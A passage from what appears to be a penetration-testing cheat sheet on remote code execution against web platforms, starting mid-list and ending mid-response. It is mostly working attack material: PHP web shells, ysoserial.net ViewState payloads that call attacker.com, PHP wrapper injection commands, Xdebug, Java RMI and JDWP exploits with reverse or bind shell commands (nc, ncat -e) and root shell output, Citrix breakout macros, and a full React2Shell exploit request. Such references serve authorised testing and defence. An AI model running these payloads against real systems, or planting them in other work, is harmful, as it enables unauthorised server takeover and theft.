+ shell_exec() function: <?php echo shell_exec($_GET['cmd']); ?>
+ system() function: <?php system($_GET['cmd']); ?>
+ passthru() function: <?php echo passthru($_GET['cmd']); ?>
+ exec() function: <?php echo exec($_POST['cmd']); ?>
```

-----------------

### II. Classic Web RCE techniques
#### Technique 1: Remote Code Execution Through IBM Domino’s Web Administration Console
```
➤ Step 1. Log into the IBM Domino Web Administrator console and browse the Web Administrator database named "webadmin.nsf"
	   - https://target-IP-or-Url/webadmin.nsf
➤ Step 2. Click on "Server" and then "Status" 
➤ Step 3. Select "Quick Console" (or "Live Console")
➤ Step 4. Enter the OS command with any arguments directly in the "Domino Command" box and then click "Send"
```

#### Technique 2: Remote Code Execution Through the Web-Based Groovy Script Console in Jenkins
```
➤ Step 1. Log into a Jenkins Web console with admin privileges (e.g. admin access is uncredentialed or whith default admin credentials 'admin:password' have not been changed)

➤ Step 2. Browse the Jenkins web-based groovy script console that allows to execute OS commands on the underlying Windows server.
	   - https://target-IP-or-Url-of-Jenkins-Website/script

➤ Step 3. Execute OS command using the groovy script console in jenkins
           Basic examples:
	   - print "cmd /c whoami >> C:\\Temp\\test.txt".execute().text   	//for a Windows server
	   - print "ls /".execute().text					//for a Linux server
```

#### Technique 3: Remote Code Execution Through the Web-Based Groovy Script Console in Liferay CMS
```
➤ Step 1. Log into a Liferay CMS Web portal with admin privileges (e.g. default admin credentials 'test@liferay.com:test')

➤ Step 2. Browse the Liferay web-based groovy script console that allows to execute OS commands on the underlying server (windows or linux).
	   - Location: Control Panel > Server Administration > Script
	   - URL: https://LIFERY-CMS-URL/group/control_panel/manage?p_p_id=com_liferay_server_admin_web_portlet_ServerAdminPortlet&p_p_lifecycle=0&p_p_state=maximized&p_p_mode=view&_com_liferay_server_admin_web_portlet_ServerAdminPortlet_mvcRenderCommandName=%2Fserver_admin%2Fview&_com_liferay_server_admin_web_portlet_ServerAdminPortlet_tabs1=script

➤ Step 3. Execute OS command using the groovy script console
           - Basic example of code to enter in the groovy script box to execute the 'whoami' command if the Liferay is running on a Linux server
		def sout = new StringBuilder(), serr = new StringBuilder()
		def proc = 'whoami'.execute()
		proc.consumeProcessOutput(sout, serr)
		proc.waitForOrKill(1000)
		println "out> $sout err> $serr"
```

#### Technique 4: Remote Code Execution Through Native Functionality in SAS Software
<i/>SAS software provides several native language features that can execute operating-system commands from a SAS session, including notably the X statement, the %SYSEXEC macro statement and the CALL SYSTEM routine.
Note that SAS server security policies must permit the relevant functionality. OS command execution can be disabled. </i>
```    
➤ Step 1. Log into the SAS studio web interface (development application for SAS)
➤ Step 2. Create a new SAS program
➤ Step 3. Use native SAS features in your SAS code to execute OS commands  
           + Example 1: Executing a UNIX command using the 'X Statement' (X command ; )
	         > SAS code: "x ls -l;" 
           + Example 2: Executing a UNIX command using the 'CALL SYSTEM' routine from a DATA step
	     	 > SAS code: "data _null_; call system ('id > /tmp/audit.txt'); run;"
           + Example 3: Executing several UNIX commands using the '%SYSEXEC macro'
	    	 > SAS code: "%macro pwdls;   %sysexec %str(pwd;ls -l);   %mend pwdls;   %pwdls;"
➤ Step 4. Run your SAS program to execute the OS commands on the remote SAS underlying server
```


#### Technique 5. Remote Code Execution Through Insecurely Configured ASP.NET ViewState
> Exploiting Insecure ASP.NET ViewState Deserialization for Remote Code Execution
<i/>Note: It is generally possible to run code on a web server where a valid ViewState can be forged. This can be done if the MAC validation feature has been disabled or by knowing the validation and/or decryption keys and its algorithm used by the .NET Framework.</i>
<i/>Usefull links: https://notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net and https://soroush.me/blog/2019/04/exploiting-deserialisation-in-asp-net-via-viewstate/</i>
```
Example 1 - Context: .Net framework < 4,5 and EnableViewStateMac=true and ViewStateEncryptionMode=false and a default/pre-shared machine key is used
-----------------------------------------------------------------------------------------------------------------------------------------------------
➤ Step 1. Use the tool 'blacklist3r.py' to detect if a pre-shared machine key is used by a target .NET Web application
           - Tool: https://github.com/NotSoSecure/Blacklist3r
           - python examples/blacklist3r.py --url https://target-website.com/any-web-page.aspx
	         Matching MachineKeys found!
	         validationKey: C50B3C89CB21F4F1422FF158A5B42D0E8DB8CB5CDA1742572A487D9401E3400267682B202B746511891C1BAF47F8D25C07F6C39A104696DB51F17C529AD3CABE validationAlgo: SHA1

➤ Step 2. Grab a '__VIEWSTATEGENERATOR' value (modifier e.g. '306A601A') from a web page of the target .NET Web application

➤ Step 3. Generate a signed (OS command) payload with the tool 'ysoserial.net' and the pre-shared validation key and the '__VIEWSTATEGENERATOR' value
           - Tool: https://github.com/pwntester/ysoserial.net
           - C:\temp> .\ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd.exe /c nslookup <snip>.oastify.com" --islegacy --isdebug --apppath="/auditaspx/"  --validationalg="SHA1" --validationkey="C50B3C89CB21F<snip>" --generator=306A601A
           OR
           - C:\temp> .\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName" --generator=306A601A --validationalg="SHA1" --validationkey="C50B3C89CB21F<snip>"

➤ Step 4. Send an HTTP POST request with the generated "_ViewState=<signed-payload-with-yoserial>" to a Web page of the target Website to execute an arbitrary OS command on the underlying Windows server
           - Example:
             POST /any-web-page.aspx HTTP/1.1
             Host: target-website.com
             Cookie: <SNIP>
             <SNIP>
             Connection: close
		
             __VIEWSTATE=<signed-payload-generated-with-yoserial>&__VIEWSTATEGENERATOR=306A601A&__EVENTVALIDATION=<SNIP>&<SNIP>
```
```
Example 2 - Context: Any .Net framework version and EnableViewStateMac=False and ViewStateEncryptionMode=false
--------------------------------------------------------------------------------------------------------------
➤ Step 1. Identify that both the ViewState MAC and encryption are disabled for a target .Net Web application using the Burp Web proxy

➤ Step 2. Generate a malicious (OS command) payload with the tool 'ysoserial.net'
           - Tool: https://github.com/pwntester/ysoserial.net
           - C:\temp> ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName"

➤ Step 3. Send an HTTP POST request with the generated "_ViewState=<payload-gnerated-with-yoserial>" to a Web page of the target Website to execute an arbitrary OS command on the underlying Windows server
```
```
Example 3 - Context: .Net framework > 4,5 and EnableViewStateMac=true and ViewStateEncryptionMode=true and We have access to the 'web.config' file
--------------------------------------------------------------------------------------------------------------------------------------------------
➤ Step 1. Get unauthorized access to the 'web.config' file of a .Net Web application by exploiting for example a file path traversal vulnerability 
           - Note: the validation and decryption keys and algorithms can be found within the machineKey section of the configuration file 'web.config' (or machine.config)

➤ Step 2. Generate a malicious payload with the tool 'ysoserial.net'
           - Tool: https://github.com/pwntester/ysoserial.net
           - C:\> ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "nslookup <snip>4v913vu1lpfd4.oastify.com"

➤ Step 3. Grab a '__VIEWSTATEGENERATOR' value (modifier e.g. '306A601A') from a web page of the target .NET Web application

➤ Step 4. Generate a signed/encrypted (OS command) payload using the tool 'viewgen'
           - Tool: https://github.com/0xACB/viewgen
           - $ viewgen --webconfig web.config --modifier <MODIFIER-value> <signed-encrypted-payload-generated-with-yoserial>

➤ Step 5. Send an HTTP POST request with the generated "_ViewState=<signed-encrypted-payload-generated-with-yoserial>" to a Web page of the target Website to execute arbitrary OS command on the underlying Windows server
```
#### Technique 6. Remote Code Execution Through the Exploitation of PHP Wrappers in PHP Web Applications
<i/>PHP wrappers enable to achieve Remote Code Execution (RCE) through LFI vulnerabilities when include functions have execute privileges.</i>
```
➤ Example 1 - Wrapper 'data://'
  -----------------------------
   + The PHP stream wrapper 'data://' lets PHP read data embedded directly in a string, rather than from a separate file. 
     PHP documents it as supporting reading, while writing and appending are not supported. It can be used by functions such as file_get_contents(), fopen(), and include.
     The security impact depends on which function uses the wrapper and whether the application lets an attacker control the input.

   + Requirements: 
	 - User input reaches include, include_once, require, or require_once.
	 - The application does not restrict the allowed filename or wrapper.
	 - 'allow_url_include' is enabled. This configuration can be checked in the php.ini file.
	 - 'allow_url_fopen' is also enabled, because PHP’s documentation states that 'allow_url_include' requires it.
   
   + Examples of payloads
     # Validate LFI vulnerability and check if 'allow_url_include' is enable
	   $ curl --user-agent "AUDIT" http://target.com/index.php?language=../../../../etc/passwd
	   $ curl --user-agent "AUDIT" http://target.com/index.php?language=data://text/plain,<?php phpinfo(); ?>
   
     # Base64 Encoded PHP / Web Shell - Note: the payload is "<?php system($_GET['cmd']);?>"
	   $ curl --user-agent "AUDIT" "https://example.com/home.php?parameter=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=&cmd=whoami"
	   $ curl --user-agent "AUDIT" "https://example.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=&cmd=dir"

     # Direct PHP code execution
	   $ wget -qO- "http://target.com/index.php?page=data://text/plain,<?php system('id'); ?>"

     # URL encoded version
	   $ wget -qO- "http://target.com/index.php?page=data://text/plain,%3C%3Fphp%20system%28%27id%27%29%3B%20%3F%3E"
```
```
➤ Example 2 - Wrapper php://input
  -------------------------------
   + The 'php://input' wrapper reads raw POST data, allowing PHP code execution through POST requests.
     Using 'php://input' generally requires URL-style inclusion to be permitted, so you should verify the exact PHP version and configuration rather than assume it works with both settings disabled.
	 
   + Requirements:
    - The attribute allow_url_include must be set. This configuration can be checked in the php.ini file.
    - User-controlled input reaches include or require	
    - The application accepts php://input as the selected stream	
    - The HTTP request has a suitable raw body	
    - PHP treats the included stream as PHP source	
    - URL-style stream inclusion is allowed in that environment	

   + Examples of payloads
     # Validate LFI vulnerability and 'php://input' support
       $ curl "http://target.com/index.php?language=../../../../etc/passwd"
       $ curl "http://target.com/view.php?file=../../../../etc/passwd"
       $ curl -X POST --data '<?php echo "PHP Input Works!"; ?>' "http://target.com/index.php?language=php://input"
       $ curl -X POST --data '<?php echo "PHP Input Works!"; ?>' "curl "http://target.com/view.php?file=php://input"

     # Then send PHP code and execute OS commands via POST data
       $ curl -X POST --data '<?php echo "PHP Input Works!"; ?>' "http://target.com/index.php?language=php://input"
       $ curl -X POST --data "<?php echo shell_exec('whoami'); ?>" "https://example.com/index.php?page=php://input%00" -k -v
       $ curl -X POST --data "<?php echo shell_exec('whoami'); ?>" "https://example.com/index.php?parameter=php://input"
       $ curl -X POST --data '<?php system("id"); ?>' "http://target.com/index.php?page=php://input"
	   
     # Web shell via POST
       $ curl -X POST --data '<?php system($_GET["cmd"]); ?>' "http://target.com/index.php?page=php://input&cmd=whoami"
       $ curl -X POST --data '<?php system($_GET["cmd"]); ?>' "http://target.com/index.php?language=php://input&cmd=uname -a"
```
```
➤ Example 3 - Wrapper expect://
  --------------------------------
   + Requirement: The 'expect' extension is required (note: it is usually disabled by default). The expect wrapper doesn't required the allow_url_include configuration.
   + Examples:
       $ curl --user-agent "AUDIT" "https://example.com/index.php?page=expect://whoami"
       $ curl --user-agent "AUDIT" "https://example.com/?parameter=expect://whoami"
       $ curl --user-agent "AUDIT" "http://target.com/index.php?page=expect://ls -la /"
       $ curl --user-agent "AUDIT" "http://target.com/index.php?page=expect://cat /etc/passwd"
```

#### Technique 7: Remote Code Execution through misconfigured Xdebug in a PHP Web Application
<i/>XDebug is a PHP extension used for debugging PHP code. When remote debugging mode is enabled with appropriate settings, an attacker can execute arbitrary PHP code on the target server by exploiting the debug protocol (DBGp).</i>
```
+ Requirements:
  - For XDebug version 2.x
    + xdebug.remote_connect_back = 1
    + xdebug.remote_enable = 1
  - For XDebug version 3.x
    + xdebug.mode = debug
    + xdebug.discover_client_host = 1
    + xdebug.client_host = 1

➤ Example 1 - Attack from a Kali Linux VM

	┌──(kali㉿kali)-[~/Documents/Tools/PHP-Xdebug]
	└─$ python3 exploit-xdebug.py -t http://192.168.1.61/phpinfo.php -c 'shell_exec("whoami");' --dbgp-ip 192.168.1.147            
	INFO - [+] Server ('0.0.0.0', 9000) started
	INFO - [+] Server ('0.0.0.0', 9003) started
	INFO - [+] Trigger debug session
	INFO - [+] Recieve data from ('192.168.1.61', 50035)
	INFO - [+] Recieve data: <?xml version="1.0" encoding="iso-8859-1"?>
	<response xmlns="urn:debugger_protocol_v1" xmlns:xdebug="https://xdebug.org/dbgp/xdebug" command="eval" transaction_id="1"><property type="string" size="30" encoding="base64"><![CDATA[d2luLW41NzBqMjNnbjVmXGFkbWluaXN0cmF0b3IK]]></property></response>
	
	INFO - [+] Result: WindowsServer2022\administrator

➤ Example 2 - Attack from a Windows VM

	C:\Python314> python.exe .\PHP-Xdebug-RCE.txt -t http://target.com/home.php -c "shell_exec('whoami /all');" --dbgp-ip 192.168.1.144
	INFO - [+] Server ('0.0.0.0', 9000) started
	INFO - [+] Server ('0.0.0.0', 9003) started
	INFO - [+] Trigger debug session
	INFO - [+] Recieve data from ('192.168.1.61', 51609)
	INFO - [+] Recieve data: <?xml version="1.0" encoding="iso-8859-1"?>
	<response xmlns="urn:debugger_protocol_v1" xmlns:xdebug="https://xdebug.org/dbgp/xdebug" command="eval" transaction_id="1"><property type="string" size="2067" encoding="base64"><![CDATA[ClVTRVIgS<SNIP>sbC1rbm93biBncm91cCBTLTEtMi0xICAgICAgTWFuZGF0b3J5IGdyb3VwLCBFbmFibGVkIGJ5IGRlZmF1bHQsIEVuYWJsZWQgZ3JvdXAKTlQgQVVUSA==]]></property></response>
	
	INFO - [+] Result:
	USER INFORMATION
	----------------
	
	User Name                    SID
	============================ ============================================
	WindowsServer2022\svc_php S-1-5-21-3477406943-105822864-476898345-1004
	<SNIP>
```

#### Technique 8. Remote Code Execution Through Misconfigured Java RMI
<i/>Note: Insecure configuration of the Java RMI APIs used by multiple Java products could lead to unauthenticated remote code execution (RCE). Usefull links: https://book.hacktricks.xyz/network-services-pentesting/1099-pentesting-java-rmi and https://swisskyrepo.github.io/PayloadsAllTheThings/Java%20RMI/</i>
```
➤ Step 1. Identify JAVA RMI APIs that are exposed on the Internet or on the internal network of the company that you are auditing.
	  The default ports of Java RMI APIs are: 1090, 1098, 1099, 1199, 4443-4446, 8999-9010, 9999.

           + Example 1 - Nmap port scan
             --------------------------
	     $ nmap -Pn -sV -p <TARGET_PORTS> <TARGET_IP>
	       <SNIP>
	       PORT      STATE SERVICE      VERSION
	       1090/tcp  open  ssl/java-rmi Java RMI
	       9010/tcp  open  java-rmi     Java RMI
	       <SNIP>

           + Example 2 - Nmap port scan with the NSE scripts: rmi-dumpregistry, rmi-vuln-classloader
             ---------------------------------------------------------------------------------------
	     $ nmap  -Pn -v -sV --script "rmi-dumpregistry or rmi-vuln-classloader" -p <TARGET_PORT> <TARGET_IP>
	       1089/tcp open  java-rmi Java RMI
	       | rmi-vuln-classloader:
	       |   VULNERABLE:
	       |   RMI registry default configuration remote code execution vulnerability
	       |     State: VULNERABLE
	       |       Default configuration of RMI registry allows loading classes from remote URLs which can lead to remote code execution.
	       | rmi-dumpregistry:
	       |   jmxrmi
	       |     javax.management.remote.rmi.RMIServerImpl_Stub
	       <SNIP>

           + Example 3 - Scanning with the Java RMI vulnerability scanner "RMG" (https://github.com/qtc-de/remote-method-guesser)
             --------------------------------------------------------------------------------------------------------------------
	     $ rmg scan <TARGET_IP> --ports 0-65535
	     [+] Scanning 6225 Ports on XXX.XX.XX.XX for RMI services.
	     [+]   [HIT] Found RMI service(s) on XXX.XX.XX.XX:40393 (DGC)
	     [+]   [HIT] Found RMI service(s) on XXX.XX.XX.XX:1090  (Registry, DGC)
	     [+]   [HIT] Found RMI service(s) on XXX.XX.XX.XX:9010  (Registry, Activator, DGC)
	     [+]   [6234 / 6234] [#############################] 100%
	     [+] Portscan finished.


➤ Step 2. Enumerate the JAVA RMI APIs and try to identify insecure default configuration and/or vulnerable APIs

           + Example 1 - Enumeration of remote methods using the Java RMI vulnerability scanner "RMG" (with the "enum" command)
             ------------------------------------------------------------------------------------------------------------------
	     $ rmg enum <TARGET_IP> <TARGET_PORT>
	     [+] RMI registry bound names:
	     [+]   - plain-server2
	     [+]     --> eu.tneitzel.rmg.server.interfaces.IPlainServer (unknown class)
	     [+]         Endpoint: <FQDN>:42273 ObjID: [-49c48e31:17d6f8692ae:-7ff7, -3079588349672331489]
	     [+]   - legacy-service
	     [+]     --> eu.tneitzel.rmg.server.legacy.LegacyServiceImpl_Stub (unknown class)
	     [+]         Endpoint: <FQDN>:42273 ObjID: [-49c48e31:17d6f8692ae:-7ffc, -2969569395601583761]
	     [+]
	     [+] RMI server codebase enumeration:
	     [+]   - http://iinsecure.example/well-hidden-development-folder/
	     [+]     --> eu.tneitzel.rmg.server.legacy.LegacyServiceImpl_Stub
	     [+]     --> eu.tneitzel.rmg.server.interfaces.IPlainServer
	     [+]
	     [+] RMI server String unmarshalling enumeration:
	     [+]   - Caught ClassNotFoundException during lookup call.
	     [+]     --> The type java.lang.String is unmarshalled via readObject().
	     [+]     Configuration Status: Outdated
	     [+]
	     [+] RMI registry localhost bypass enumeration (CVE-2019-2684):
	     [+]   - Caught NotBoundException during unbind call (unbind was accepeted).
	     [+]     Vulnerability Status: Vulnerable
             <SNIP>


           + Example 2 - Enumeration/brute-force of remote methods using the Java RMI vulnerability scanner "RMG" (with the "guess" command)
             -------------------------------------------------------------------------------------------------------------------------------
	     $ rmg guess <TARGET_IP> <TARGET_PORT>
	     [+] Reading method candidates from internal wordlist rmg.txt
	     [+] 	752 methods were successfully parsed.
	     [+] Reading method candidates from internal wordlist rmiscout.txt
	     [+] 	2550 methods were successfully parsed.
	     [+]
	     [+] Starting Method Guessing on 3281 method signature(s).
	     [+] 	MethodGuesser is running:
	     [+] 		--------------------------------
	     [+] 		[ plain-server2  ] HIT! Method with signature String execute(String dummy) exists!
	     [+] 		[ plain-server2  ] HIT! Method with signature String system(String dummy, String[] dummy2) exists!
	     [+] 		[ legacy-service ] HIT! Method with signature void logMessage(int dummy1, String dummy2) exists!
	     [+] 		[ legacy-service ] HIT! Method with signature void releaseRecord(int recordID, String tableName, Integer remoteHashCode) exists!
	     [+] 		[ legacy-service ] HIT! Method with signature String login(java.util.HashMap dummy1) exists!
	     [+] 		[6562 / 6562] [#####################################] 100%
	     [+] 	done.
	     [+]
	     [+] Listing successfully guessed methods:
	     [+] 	- plain-server2 == plain-server
	     [+] 		--> String execute(String dummy)
	     [+] 		--> String system(String dummy, String[] dummy2)
	     [+] 	- legacy-service
	     [+] 		--> void logMessage(int dummy1, String dummy2)
	     [+] 		--> void releaseRecord(int recordID, String tableName, Integer remoteHashCode)
	     [+] 		--> String login(java.util.HashMap dummy1)


➤ Step 3. Exploit the insecure JAVA RMI APIs identified in the previous step to remotely execute commands (RCE)

          - Notes:
            + Multiple exploits/attacks exist depending on the configuration of the Java RMI services available.
            + Several tools can be used:
              > Remote-Method-Guesser - Java RMI Vulnerability Scanner (Github - https://github.com/qtc-de/remote-method-guesser)
              > Beanshooter - MX enumeration and attacking tool (Github - https://github.com/qtc-de/beanshooter)
              > Metasploit framework (exploit/multi/misc/java_rmi_server)
              > ...

           + Example 1 - Abusing well known RMI components with the Java RMI vulnerability scanner "RMG"
             -------------------------------------------------------------------------------------------
             Whereas modern RMI servers apply deserialization filters on these well known RMI components (JEP290),older servers may
             still be vulnerable to deserialization attacks. The tool "Remote-Method-Guesser" allows to verify this by using the serial action,
             that can perform deserialization attacks on the Activator, Distributed Garbage Collector (DGC) or the RMI registry.

             $ rmg serial <TARGET-IP> <TARGET-PORT> CommonsCollections6 'nc <Attacker-Box-IP> 4444 -e ash' --component reg
             [+] Creating ysoserial payload... done.
             [+] Attempting deserialization attack on RMI Registry endpoint...
             [+] 	Caught ClassCastException during deserialization attack.
             [+] 	Deserialization attack was probably successful :)

             $ nc -vlp 4444
             Ncat: Listening on 0.0.0.0:4444
             <SNIP>
             id
             uid=0(root) gid=0(root) groups=0(root)


           + Example 2 - RCE using the tool "Beanshooter" with the "TonkaBean" command
             -------------------------------------------------------------------------
             The TonkaBean is a custom MBean that is implemented by the beanshooter project and allows file system access and
             command execution on the JMX server. Its actions can be accessed by using the tonka operation, followed by the desired action.
             The exec action can be used to invoke a single command on the JMX service:

             //beanshooter tonka exec <TARGET-IP> <TARGET-PORT> <CMD>
             $ beanshooter tonka exec 172.17.0.2 9010 id
             [+] Invoking the executeCommand method with argument: id
             [+] The call was successful
             [+]
             [+] Server response:
             uid=0(root) gid=0(root) groups=0(root)
             <SNIP>


           + Example 3 - RCE using the tool "Beanshooter" with the "standard" action/command
             -------------------------------------------------------------------------------
             The standard action deploys a StandardMBean that implements the TemplateImpl class to achieve different targets.
             This technique was identified by Markus Wulftange and beanshooter implements it to allow command execution, file
             upload and TonkaBean deployment.

             //beanshooter standard <TARGET-IP> <TARGET-PORT> exec <CMD>
             $ beanshooter standard 172.17.0.2 9010 exec 'nc 172.17.0.1 4444 -e ash'
             [+] Creating a TemplateImpl payload object to abuse StandardMBean
             [+] 	Deplyoing MBean: StandardMBean
             [+] 	MBean with object name de.qtc.beanshooter:standard=3873612041699 was successfully deployed.
             [+] 	Caught NullPointerException while invoking the newTransformer action.
             [+] 	This is expected bahavior and the attack most likely worked :)
             [+] 	Removing MBean with ObjectName de.qtc.beanshooter:standard=3873612041699 from the MBeanServer.
             [+] 	MBean was successfully removed.
             <SNIP>

             $ nc -vlp 4444
             <SNIP>
             Ncat: Listening on 0.0.0.0:4444
             id
             uid=0(root) gid=0(root) groups=0(root)


           + Example 4 - RCE using Metasploit
             --------------------------------
	     use exploit/multi/misc/java_rmi_server
	     RHOSTS <IPs>
	     set RPORT <PORT>
	     # configure also the payload if needed
	     run
```
#### Technique 9. Remote Code Execution Through an Exposed Java Debug Wire Protocol (JDWP) Interface
<i/>Note: The Java Debug Wire Protocol lacks of authentication and encryption mechanisms.</i>
```
➤ Step 1. Use the NMAP port scanner to discover a Java Debug Wire Protocol (JDWP) interface exposed on your target network.
          Examples:
	   $ nmap -sV <target-IP> -p 0-65535
	     <SNIP>
	     PORT     STATE SERVICE VERSION
	     8000/tcp open  jdwp    Java Debug Wire Protocol (Reference Implementation) version 1.6 1.6.0_17

	   $ nmap-sT <target> -p <port> --script=+jdwp-info
	     PORT     STATE SERVICE REASON
	     2010/tcp open  search  syn-ack
	     | jdwp-info:
	     |   Available processors: 4
	     |   Free memory: 15331736
	     <SNIP>
	     |   Name of the OS: Windows 2016
	     <SNIP>
	     |   java version 1.8.0_421
	     <SNIP>

➤ Step 2. Exploit the open JWDP service to perform a remote code execution (RCE) and compromise the underlying server

	   + Example 1 - Using the tool "jdwp-shellifier" (https://github.com/IOActive/jdwp-shellifier)
	     $ ./jdwp-shellifier.py -t 192.168.2.9 -p 8000 --cmd 'ncat -l -p 1337 -e /bin/bash' 					# Exec something
	     $ ./jdwp-shellifier.py -t 192.168.2.9 -p 8000 --break-on 'java.lang.String.indexOf' --cmd 'ncat -l -p 1337 -e /bin/bash'   # Uses java.lang.String.indexOf as breakpoint instead of java.net.ServerSocket.accept

	   + Example 2 - Using the NSE NMAP script "jdwp-exec" which allows to inject and execute a Java class file that executes the supplied shell command and returns its output.
	     $ nmap -sT <target> -p <port> --script=+jdwp-exec --script-args cmd="date"
	     <SNIP>
	     PORT     STATE SERVICE REASON
	     8000/tcp open  search  syn-ack
	     | jdwp-exec:
	     |   date output:
	     |   Sat Aug 19 12:21:11 Central European Daylight Time 2016
	     |_

```
#### Technique 10. Remote Code Execution Through Security Weaknesses in a Citrix Virtual Apps Portal
<i/>There are multiple ways to bypass Citrix restrictions and execute OS commands if a Citrix Virtual Apps portal is not properly hardened.
Very often Citrix portals publish at least Web browser(s) software and MS Office software.</i>

```
Example 1 - You have access to Office software (e.g., excel) on a Citrix portal 

➤ Step 1. In Excel,on the File tab, go to Options > Customize Ribbon.
➤ Step 2. Under "Customize the Ribbon" and under Main Tabs, select the Developer check box, and then press OK.
➤ Step 3. Go to the Developper tab and create a new macro and insert the following VBA code:

	+ Example 1 - Starting PowerShell
		Sub test()
			Dim RETVAL
			RETVAL = Shell("C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 1)
		End Sub

	+ Example 2 - Executing OS commands using "cmd /K"
		Sub mycmd()
			Dim Result As String
			Dim Name As String
			Dim mycmd As String
			mycmd = "cmd.exe /k hostname"
			'mycmd = Sheet1.Cells(1, 1)
			'Name = "Shell command result"
			'Sheets.Add , Sheets(Sheets.Count)
			'Sheets(Sheets.Count).Name = Name
			Shell (mycmd)
			'Sheets(Sheets.Count).Cells(16, 2) = Result
			MsgBox "Command successfully executed."
		End Sub

	+ Example 3 - Gaining an "file explorer"
		Sub BrowseFolder  
			Set oXL=CreateObject("Excel.Application")  
			File_Name=oXL.GetOpenFilename("All Files (*.*),*.*",,"Select file",False)  
			If File_Name = "False" then  
			Msgbox "Try Again"  
			Set oXL=nothing  
			Exit sub  
			End If  
			ActiveDocument.Variables("vFileName").SetContent File_Name, True  
		End Sub
➤ Step 4. Save and run the macro to excute your commands. 
```
```
Example 2 - You have access to a Web browser on a Citrix portal (msedge, firefox, chrome) 

➤ Step 1. Use one of the multiple Web browser functions to start a Windows file explorer such as for examples:
	A - "Properties" > "Security" > "Certificates" > "Add or Import" > "Browse" button => Done !
	B - "File" or "Save as" buttons => Done !
	C - Use the "Help", "Open", "Search" and "Print" features
➤ Step 2. Then browse the Windows file system, and:
	+ Option 1 
	  Select and double click on "cdm.exe" or "powershell.exe". If you are blocked  try to copy the binary "cdm.exe" 
	  or "powershell.exe" and to rename it to "msedge", "notepad" or "explorer.exe" to bypass basic restrictions based
	  on binary name and to be able to run it.

	+ Option 2
	  Create a batch file (e.g., cmd.bat) with:
	  - cmd.exe
	  or
	  - echo off
	  command
	  echo on

	+ Option 3 
	  Create a Host Scripting File (cmd.vbs) with:
	    Option Explicit
	    Dim objShell
	    Set objShell = CreateObject("WScript.Shell")
	    objShell.Run "%comspec% /k"
	    WScript.Quit 	
➤ Step 3. Obtain a command prompt (cmd or powershell)		
```
```
Example 3 - You have access to the following software on a Citrix portal: SQLDevelopper, WinSCP, Putty, or SAPGui.
	  + Use the "Help" or "About" page to pop-up the default browser (for example by clicking on an URL/HyperLink)
	  + Use the "Print" or "Save" or "Import" or "Export" function to pop-up a Windows file explorer and then create and open an excel file or a .bat file
	  + Play with the plugins and add-ons 
```
```
Example 4 - You have access to the 'Adobe PDF file reader' software on a Citrix portal
	  + Use the "Save as" or "Print" function to pop-up a Windows file explorer and then create and open an excel file or a .bat file
	  + Use the "Browser" function to browse local and network share folders and then escape from the CITRIX restricted environment/sandbox
```
```
Example 5 - Alter the default .ICA file (e.g., Application-cible.ICA)
	  + Examples:
	    > InitialProgram=cmd.exe
	    > InitialProgram=c:\windows\system32\cmd.exe
	    > InitialProgram=explorer.exe
```
```
Example 6 - Use keyboard shortcuts and hotkeys to break-out from a Citrix restricted environment
> Ctrl + h				View History
> Ctrl + n				New Browser
> Shift + Left Click	New Browser 
> Ctrl + o				Internet Address (browse feature)
> Ctrl + p				Print (to file) 
> Right Click (Shift + F10) 
  - Save Image As
  - View Source
> F1					Jump to URL
> SHIFT + F2			Toggle Title Bar 
> SHIFT + F1			Local Task List
> SHIFT + F3			Close Remote Application
> CTRL + F1				Displays Windows Security Desktop – Ctrl+Alt+Del
> CTRL + F2				Remote Task List
> CTRL + F3				Remote Task Manager (Ctrl+Shift+ESC)
> ALT + F2				Cycle through programs 
> ALT+PLUS				Alt+TAB
> ALT+MINUS				ALT+SHIFT+TAB
```
#### Technique 11. Remote Code Execution Through the Exploitation of Unpatched Vulnerabilities
```
Example 1 - React2Shell (CVE-2025-55182 - Unauthenticated React Server Components Flight Protocol Deserialization RCE) 

+ Notes:
  - React2Shell affects vulnerable React Server Components releases including 19.0.0, 19.1.0, 19.1.1, and 19.2.0; the corresponding fixed React releases include 19.0.1, 19.1.2, and 19.2.1. 
  - For Next.js, compare the deployed version against the vendor’s affected-version guidance rather than inferring it from the browser bundle. Vercel’s bulletin identifies Next.js 15.0.0 through 16.0.6 as affected and recommends upgrading affected deployments

➤ Step 1: Determine whether the deployed React or React Server Components version is affected by React2Shell (CVE-2025-55182).
        > Use a React2Shell scanner (python script) from a reputable GitHub page
		> Use Nmap’s react2shell.nse. 
		  $ nmap -sV --script ./nse/detect_react2shell.nse -p 3000,443 --script-args detect_react2shell.verbose=true target.example.com

➤ Step 2: Send a malicious HTTP POST request with the OS command to execute in the parameter "_response" (e.g., process.mainModule.require('child_process').execSync('WHOAMI').toString().trim();).

		POST / HTTP/1.1
		Host: 192.168.XX.XX:3000
		Next-Action: x
		Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
		Content-Length: 762
		
		------WebKitFormBoundaryx8jO2oVc6SWP3Sad
		Content-Disposition: form-data; name="0"
		{
		  "then": "$1:__proto__:then",
		  "status": "resolved_model",
		  "reason": -1,
		  "value": "{\"then\":\"$B1337\"}",
		  "_response": {
		    "_prefix": "var res=process.mainModule.require('child_process').execSync('whoami').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});",
		    "_chunks": "$Q2",
		    "_formData": {
		      "get": "$1:constructor:constructor"
		    }
		  }
		}
		------WebKitFormBoundaryx8jO2oVc6SWP3Sad
		Content-Disposition: form-data; name="1"
		"$@0"
		------WebKitFormBoundaryx8jO2oVc6SWP3Sad
		Content-Disposition: form-data; name="2"
		[]
		------WebKitFormBoundaryx8jO2oVc6SWP3Sad--

➤ Step 3: Receive the result of your OS command in the header 'x-action-redirect:' of the HTTP response

		HTTP/1.1 303 See Other
		Vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch, Accept-Encoding
		Cache-Control: no-store, must-revalidate
